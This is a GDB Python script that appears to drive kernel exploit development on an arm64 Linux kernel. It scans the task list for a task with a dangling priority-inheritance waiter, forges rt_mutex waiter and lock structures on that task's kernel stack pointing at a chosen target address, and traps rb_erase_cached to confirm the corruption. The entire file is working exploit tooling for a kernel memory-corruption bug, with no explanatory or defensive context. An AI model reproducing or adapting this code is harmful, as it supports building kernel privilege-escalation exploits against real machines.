import gdb
inf=gdb.selected_inferior()
def rd(a,n=8):
    try: return int.from_bytes(inf.read_memory(a,n).tobytes(),'little')
    except Exception: return None
def wr(a,v,n=8):
    inf.write_memory(a,(v & ((1<<(8*n))-1)).to_bytes(n,'little'))
TASKS=0x348; PBO=0x6e8; STACK=0x20; PID=0x448; COMM=0x5f0
pause=int(gdb.parse_and_eval("$pause")) if gdb.parse_and_eval("$pause") else 0
# 找 pbo != 0 的任务
base=int(gdb.parse_and_eval("(unsigned long)&init_task")); head=base+TASKS; cur=rd(head); tgt=0
for _ in range(400):
    if not cur or cur==head: break
    t=cur-TASKS; pbo=rd(t+PBO)
    if pbo:
        tgt=(t,pbo); break
    cur=rd(cur)
if not tgt:
    gdb.write("NO_DANGLING\n")
else:
    t,pbo=tgt; stk=rd(t+STACK)
    waiter=pbo; lock=stk+0x3e00; target=stk+0x3f00
    wr(waiter+0x00, target-8); wr(waiter+0x08,0); wr(waiter+0x10,0)
    wr(waiter+0x18,0); wr(waiter+0x20,0); wr(waiter+0x28,0)
    wr(waiter+0x30,t); wr(waiter+0x38,lock); wr(waiter+0x40,110,4)
    for off in (0x00,0x08,0x10,0x20): wr(lock+off,0)
    wr(lock+0x18,waiter)
    gdb.write("INJECT2 task=%#x pid=%s waiter=%#x lock=%#x target=%#x\n"%(t,rd(t+PID,4),waiter,lock,target))
class E(gdb.Breakpoint):
    def stop(self):
        a=int(gdb.parse_and_eval("(unsigned long)$x0")); b=int(gdb.parse_and_eval("(unsigned long)$x1"))
        gdb.write("ERASE node=%#x root=%#x OUR=%s\n"%(a,b,a==waiter))
        return False
E("rb_erase_cached", type=gdb.BP_HARDWARE_BREAKPOINT, internal=False)
if pause: wr(pause,1,4); gdb.write("RELEASED pause=%#x\n"%pause)
gdb.execute("continue")
